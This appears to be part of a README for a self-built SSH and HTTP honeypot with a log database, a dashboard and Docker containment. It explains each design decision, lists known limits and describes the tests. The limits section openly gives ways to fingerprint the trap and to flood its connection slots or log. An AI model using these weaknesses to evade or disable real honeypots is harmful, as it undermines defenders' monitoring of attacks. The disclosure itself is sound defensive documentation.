| The log has a maximum size, and old lines are never deleted | Or a flood could wash away the real attack, or fill the disk of the computer |
| The last 1,024 bytes are only for the `stopped` event | A full log can still say that it is full |
| It notices when somebody deletes the log | Linux keeps an open file without a name. Every write would work and be lost |
| Refused clients are counted, but not written | One line for each of them would help the flood. Their address is in the log already, because the limit is for addresses with other connections |
| An IPv6 network (/64) counts as one address | One customer has 2<sup>64</sup> addresses |
| All answers are fixed, and none has a part of the request in it | Or the honeypot could be used to attack others, for example with a link that runs a script |
| One SSH login is right, and not every one | One account has one password. If all of them work, every program sees that this is a trap |
| A command without an answer is not an error | "command not found" ends a program. We want to see what it does next |
| The host keys of SSH are only in memory | There is no secret on the disk. The price is a new key after each start |
| An error in a function that asyncssh calls is kept, and raised again later | asyncssh catches every error, also "the log is full". Then the honeypot would go on without a log |
| The false password is made with HMAC from the address of the client | It needs no memory, and a client that asks twice sees the same file. The key is random and new at each start |
| Everything unusual is a 404, and not a page that invites | See above. A trap that nobody believes catches nobody |
| The login page says `noindex` | A real person should not find it with a search engine, and try a real password |
| One request for each connection | Then there is no question where the second one begins. Whatever comes later is still in `data` |
| No `json.loads` and no XML parser for what a client sends | Thousands of brackets, or an entity that grows, must not be a problem here |
| It does not send a request for anybody | A real proxy would hide attackers behind this address |
| `data` is one event at the end | One event for each piece would make 200 bytes of log from 1 byte |
| It does not use the streams of `asyncio` | They read up to 256 KB from a client before I can count it |
| The accept loop gives the other tasks a turn, each time | `sock_accept()` does not wait if the next client is already there. In a flood, no timeout would end |
| An error in a trap ends one client, not the program | Whoever finds a bug must not get an off switch |
| `error` has the type and the place, not the message | The message can quote the attacker |
| No free file descriptors is a pause of a second, not the end | The same reason. And the program checks at the start if the system allows enough |
| The log and the database have mode 0600 | Real people try real passwords on the wrong server |
| The honeypot does not write into the database itself | It is the part that is attacked. It only adds lines to one file, and a slow database cannot stop it |
| `store` keeps the whole line, and only finds things with the other columns | Evidence must not be changed. And if a rule is wrong, the database can be made again |
| It takes only lines that SQLite can read too | Python accepts `NaN` in JSON, and SQLite does not. One such line would break every later question |
| A line without its newline has to wait | The honeypot is perhaps still writing it |
| `sessions` shows nothing that a client wrote | All columns are checked: numbers, an address, and words from our own code |
| It looks for its own number in the file (`application_id`) | Or it would write its tables into the database of another program |
| The dashboard has a secret in its address | Everybody on this computer can open 127.0.0.1. It also stops other websites, which can use the browser of the reader to get there |
| No password for the dashboard, and no cookie | A cookie for 127.0.0.1 goes to all ports of this computer, so also to other programs |
| It has escaping **and** a policy | One forgotten `escape()` would be enough for the attacker. With both, one mistake is not enough |
| No scripts at all, also not our own | Then the policy can be `'none'`, and there is nothing to get around |
| Nothing that a client wrote becomes a link | One wrong click would open the website of the attacker |
| The secret is only in the first message of the program | The web server of Python would write each address to the terminal, and there it could end in a log. This is switched off |
| All error pages are our own | Those of Python have a part of the request in them, and no policy |
| `PRAGMA query_only` for all commands except `store` | "Read-only" is checked by SQLite, and is not only a promise |
| It warns if it runs as root | Then a bug in it would give the whole computer |
| The firewall is in its own container | Whoever can set a rule can delete it. So the honeypot must not have this right |
| The honeypot checks the walls itself | They are in another file than the program. If one is missing, everything works, and nobody notices |
| It checks at each start, and not only the first time | After a restart of the computer, it can be faster than the firewall |
| `--contained` is in the `ENTRYPOINT` and not in the `CMD` | Who changes the ports, changes the `CMD`. The check must not get lost there |
| An unknown error of the check counts as open | "Too many open files" says nothing about the network. It must not look like a firewall |
| It tries UDP, and not TCP | With TCP, a firewall looks like a computer that does not answer. With UDP, the system says at once what it is |
| The packages have a fixed version and a SHA-256 | If PyPI ever sends another file, the build stops |
| `.dockerignore` forbids everything, and allows three things | A log or a database in this folder must never get into an image |

## Limits

- **Some letters look the same.** The dashboard shows a code for characters that cannot be seen, but not for a Cyrillic `а`, for the
  Korean letter U+3164, which looks like a space, or for U+FE0F, which is only a sign for the letter before it. `jq -a` shows a code for all of them.
- **Whoever has the address of the dashboard can read everything**, until it is stopped. It is in the history of your browser. And there is no
  HTTPS, so use it only on the same computer or with the tunnel.
- Another user of this computer cannot read the dashboard, but can keep it busy with many connections.
- The dashboard calculates everything again for each page. With 1,000 MB of log, this is slow.
- The picture has the last 60 minutes, hours or days. What is older is only in the numbers and lists.
- **It does not see a half-open scan** (`nmap -sS`). The system answers it, and no connection ever
  reaches the program. [netsentry](../06-netsentry) finds these scans in a recording.
- **Whoever has enough addresses can still stop it.** 20 addresses can take all 200 places. Then the
  honeypot sees nobody else, but `status` shows it. 100 addresses can fill 1,000 MB in 2 minutes, and
  an IPv6 customer with a /48 has 65,536 networks.
- **An attacker can find out that this is a honeypot.** The login page is the same at five addresses,
  `/.git` has only two files, and there is one answer for each connection. It is good enough for
  programs that try every server, but it does not fool a careful person.
- **This is also true for SSH.** `ls` shows nothing, `echo hello` does not answer, and the arrow keys show `^[[A`.
  The password `123456` is in this public repository. In the list of algorithms, there are some that OpenSSH does
  not have. After a restart, there is a new host key, and a client that comes back gets a warning.
- **Some SSH logins are not recorded.** If a name or a password is not UTF-8, or has a control character, asyncssh ends the
  connection before it asks this program. The log has only `connect`, `data` and `disconnect` then. Some special
  characters are changed to normal ones, for example `①` to `1`.
- **One SSH command with more than 64 KB is lost**, because it can be decrypted only as a whole. The `reason` is `size`.
- Bytes that are not UTF-8 are in a `command` as `\xff`. If somebody really types `\xff`, it looks the same.
- With SSH, one address can fill 1,000 MB of log in about an hour: 60 connections in a minute, and up to 283 KB for each.
- asyncssh is a big program that reads what attackers send. A mistake in it is a mistake here. Update it, and do not
  run this as root.
- **The `kind` is a guess from the address.** An attack in a header, such as Log4Shell in the
  `User-Agent`, is in `data`, but its `kind` is `home` or `other`. A normal page called `/shelley` is an
  `exploit`.
- A body in chunks (`Transfer-Encoding: chunked`) is only in `data`. There, no login is found. The same
  is true for XML and for uploaded files.
- There is no HTTPS. A client that tries it gets a 400, and the first bytes are in the log.
- The log has passwords as they were typed. This is the purpose, and the reason for mode 0600.
- After a restart, the false passwords are other ones. The log still knows the old ones.
- The source is the last computer on the way. It can be a proxy, or a victim itself. It is not a proof
  of who did it.
- IP addresses are personal data in many countries. See the [legal notes](#legal-notes).
- **A container is not a virtual machine.** All containers use the kernel of the computer. The walls make a bug in the honeypot
  small, but not a bug in Linux.
- **The intruder can still talk to his own client**, over the connection that he came with. So he can take out what is in the
  container. There is only the log. And he can add false lines to it, or fill the disk with files in `/log`.
- The check at the start uses UDP only. A firewall of your own that stops UDP and allows TCP would pass it.
- It checks only what it can see from the inside: not the limits for memory and programs, and not a firewall on the
  computer or at the provider. If this is the only one, it does not start.
- If only the container `firewall` is restarted by hand (`docker restart`), the honeypot stays in the old network. This is closed, but nobody
  can reach it. `docker compose restart` repairs it.
- The container has only IPv4. Do not publish it on an IPv6 address: Docker would connect for the clients, and all of
  them would have the same address in the log.
- The base image is `python:3.13-slim-trixie`, a name and not a hash. So `build --pull` brings security updates, but I
  have to trust Docker Hub that the name shows the right image.
- **The tools are only what a client says.** See "The tools". A program that is not in the table has no tag, and each one can
  change its name.
- An open connection has no tag yet, because the event `data` comes at its end.
- Two people behind one address are one session, and one person with two addresses is two. The false password can
  show the second case.
- `store` says only once that a line is no event. The next time, it begins after it.
- The first line is the name of a log. If somebody removes it, this is a new log, and all events are stored a second time.
- `store` only checks that there is still the end of a line where it stopped the last time. A small change in an old
  line can stay unnoticed. For this, [filewatch](../02-filewatch) has a signature.
- While a big log is stored for the first time, `sessions` waits 5 seconds, and then says `database is locked`.
- Nothing in the database is ever deleted. Its size is about twice the size of the log.
- After a `kill -9` or a power cut, what the open clients have sent is lost. Their `connect` is there.
- The log is written by the same task that serves the clients. If the disk is slow, everybody waits.
- For a new log, stop the program, move the file and start again. If you only rename the file, it
  goes on in the old one.
- If the log had another mode before, it keeps it.
- One `--host` for all ports. For IPv4 and IPv6 together, start it twice, with two logs.

## Tests

```bash
pytest
```

The tests start the honeypot on 127.0.0.1 and attack it with normal sockets. They never leave the
computer. On Linux, all of 127.0.0.0/8 is the same computer, so one test can be clients from many
addresses. On macOS, these tests need more addresses on `lo0`.

I also broke the code in small ways, to see if a test notices. In the core, 205 of 222 are noticed,
in the HTTP trap 349 of 360, in the SSH trap 274 of 295, for the database 345 of 384, for the dashboard 501 of
560, and for the container 48 of 50. The others are things such as a file that is not closed just before the program ends, a key of 33 bytes and not
32, the text of a message, the style of a column, or if the dashboard cuts a password after 80 or 81 characters. No
limit for a client is among them, no check of a line, and nothing about escaping or the secret.

The tests with real containers need Docker, and the internet to build the image. So they run only if you ask for them. CI
always does:

```bash
HONEYTRAP_CONTAINER=1 pytest tests/test_walls.py
```

They use another project name than `compose.yaml`, so they do not touch a honeypot that is running.

The tests take each page apart, as a browser does. With HTML as a password, the page must have the same elements as with
the password `x`. Only the test with the real browser is not in `pytest`, because Chromium would be a big dependency.
